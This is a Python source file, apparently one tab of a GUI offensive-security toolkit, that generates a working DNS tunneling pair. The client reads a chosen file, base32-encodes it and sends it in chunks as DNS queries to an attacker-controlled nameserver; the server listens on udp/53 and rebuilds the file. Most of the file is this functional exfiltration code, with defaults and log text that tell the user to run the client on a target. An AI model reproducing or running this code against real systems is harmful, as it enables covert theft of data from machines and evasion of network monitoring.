"""DNS exfil: generate a chunking client and a reassembling DNS server."""

import os
from tkinter import ttk, filedialog

from utils import BaseTab

CLIENT_SRC = r'''#!/usr/bin/env python3
"""DNS exfil client - chunks a file into DNS A queries. Authorized use only."""
import socket, base64, time

NS = "__NS__"
DOMAIN = "__DOMAIN__"
PREFIX = "__PREFIX__"
DELAY = __DELAY__
PATH = "__PATH__"
CHUNK = 48


def send(qname):
    q = b"".join(bytes([len(p)]) + p.encode() for p in qname.split(".")) + b"\x00"
    pkt = (b"\x12\x34" + b"\x01\x00" + b"\x00\x01" + b"\x00\x00"
           + b"\x00\x00" + b"\x00\x00" + q + b"\x00\x01" + b"\x00\x01")
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(2)
    try:
        s.sendto(pkt, (NS, 53))
        s.recvfrom(512)
    except Exception:
        pass
    finally:
        s.close()


def main():
    data = open(PATH, "rb").read()
    b32 = base64.b32encode(data).decode().rstrip("=")
    parts = [b32[i:i + CHUNK] for i in range(0, len(b32), CHUNK)]
    for i, part in enumerate(parts):
        send("%s%d.%s.%s" % (PREFIX, i, part, DOMAIN))
        time.sleep(DELAY)
    send("%sEND.%s" % (PREFIX, DOMAIN))
    print("sent %d chunks" % len(parts))


if __name__ == "__main__":
    main()
'''

SERVER_SRC = r'''#!/usr/bin/env python3
"""DNS exfil server - reassembles chunks received as A queries on udp/53."""
import socket, base64

DOMAIN = "__DOMAIN__"
PREFIX = "__PREFIX__"
OUT = "__OUT__"


def parse_qname(data):
    i = 12
    labels = []
    while i < len(data) and data[i] != 0:
        n = data[i]
        labels.append(data[i + 1:i + 1 + n].decode(errors="ignore"))
        i += 1 + n
    return ".".join(labels)


def main():
    chunks = {}
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.bind(("0.0.0.0", 53))
    print("listening udp/53 for *." + DOMAIN)
    while True:
        data, addr = s.recvfrom(512)
        try:
            q = parse_qname(data)
            if q.endswith(DOMAIN) and q.startswith(PREFIX):
                core = q[len(PREFIX):-(len(DOMAIN) + 1)]
                seq, _, part = core.partition(".")
                if seq == "END":
                    order = sorted(chunks, key=int)
                    blob = "".join(chunks[k] for k in order)
                    pad = "=" * (-len(blob) % 8)
                    open(OUT, "wb").write(base64.b32decode(blob + pad))
                    print("reassembled -> %s (%d chunks)" % (OUT, len(order)))
                    chunks.clear()
                else:
                    chunks[seq] = part
        except Exception:
            pass
        try:
            resp = data[:2] + b"\x81\x80" + b"\x00\x01\x00\x00\x00\x00" + data[12:]
            s.sendto(resp, addr)
        except Exception:
            pass


if __name__ == "__main__":
    main()
'''


def build_client(ns: str, domain: str, prefix: str, delay: str, path: str) -> str:
    return (CLIENT_SRC
            .replace("__NS__", ns)
            .replace("__DOMAIN__", domain)
            .replace("__PREFIX__", prefix)
            .replace("__DELAY__", delay)
            .replace("__PATH__", path))


def build_server(domain: str, prefix: str, out: str) -> str:
    return (SERVER_SRC
            .replace("__DOMAIN__", domain)
            .replace("__PREFIX__", prefix)
            .replace("__OUT__", out))


class DnsExfilTab(BaseTab):
    def __init__(self, parent):
        super().__init__(parent, "DNS Exfil",
                         "Generate a DNS tunneling pair: a client that chunks a "
                         "file into base32 DNS queries, and a server that listens "
                         "on udp/53 and reassembles them. Point the client's NS at "
                         "your server. Server needs root for port 53.")

        self.label("nameserver")
        self.ns = self.entry(16)
        self.ns.insert(0, "10.10.14.5")
        self.label("domain")
        self.domain = self.entry(20)
        self.domain.insert(0, "exfil.example.com")
        self.label("prefix")
        self.prefix = self.entry(6)
        self.prefix.insert(0, "x")
        self.label("delay")
        self.delay = self.entry(5)
        self.delay.insert(0, "0.2")

        row2 = ttk.Frame(self)
        row2.pack(fill="x", pady=(0, 6), before=self.output)
        ttk.Label(row2, text="file to exfil").pack(side="left", padx=(0, 4))
        self.path = ttk.Entry(row2, width=26)
        self.path.insert(0, "/etc/hostname")
        self.path.pack(side="left", padx=(0, 4))
        ttk.Button(row2, text="Browse", command=self.pick_file).pack(side="left", padx=(0, 8))
        ttk.Label(row2, text="output").pack(side="left", padx=(0, 4))
        self.out = ttk.Entry(row2, width=18)
        self.out.insert(0, "recovered.bin")
        self.out.pack(side="left", padx=(0, 8))
        ttk.Button(row2, text="Client", command=self.do_client).pack(side="left", padx=(0, 6))
        ttk.Button(row2, text="Server", command=self.do_server).pack(side="left", padx=(0, 6))
        ttk.Button(row2, text="Save", command=self.do_save).pack(side="left")

        self.add_input(14)
        self.input.insert("1.0", "# generated DNS exfil source appears here")
        self.generated = ""
        self.log("[dnsexfil] generate client + server, run server on the NS host "
                 "(root), run client on target. base32 over A records.")

    def pick_file(self):
        path = filedialog.askopenfilename(title="file to exfil")
        if path:
            self.path.delete(0, "end")
            self.path.insert(0, path)

    def _fields(self):
        return (self.ns.get().strip(), self.domain.get().strip(),
                self.prefix.get().strip(), self.delay.get().strip() or "0.2",
                self.path.get().strip(), self.out.get().strip() or "recovered.bin")

    def _show(self, src: str):
        self.generated = src
        self.input.delete("1.0", "end")
        self.input.insert("1.0", src)

    def do_client(self):
        ns, dom, pre, delay, path, _ = self._fields()
        self._show(build_client(ns, dom, pre, delay, path))
        self.log(f"[+] client rendered -> {ns} for *.{dom}")

    def do_server(self):
        _, dom, pre, _, _, out = self._fields()
        self._show(build_server(dom, pre, out))
        self.log(f"[+] server rendered -> listens udp/53, writes {out}")

    def do_save(self):
        if not self.generated:
            self.log("[!] generate client or server first")
            return
        path = filedialog.asksaveasfilename(
            initialfile="dnsexfil.py", defaultextension=".py",
            filetypes=[("python", "*.py"), ("all", "*.*")])
        if not path:
            return
        with open(path, "w") as f:
            f.write(self.generated)
        os.chmod(path, 0o755)
        self.log(f"[+] saved {path}")
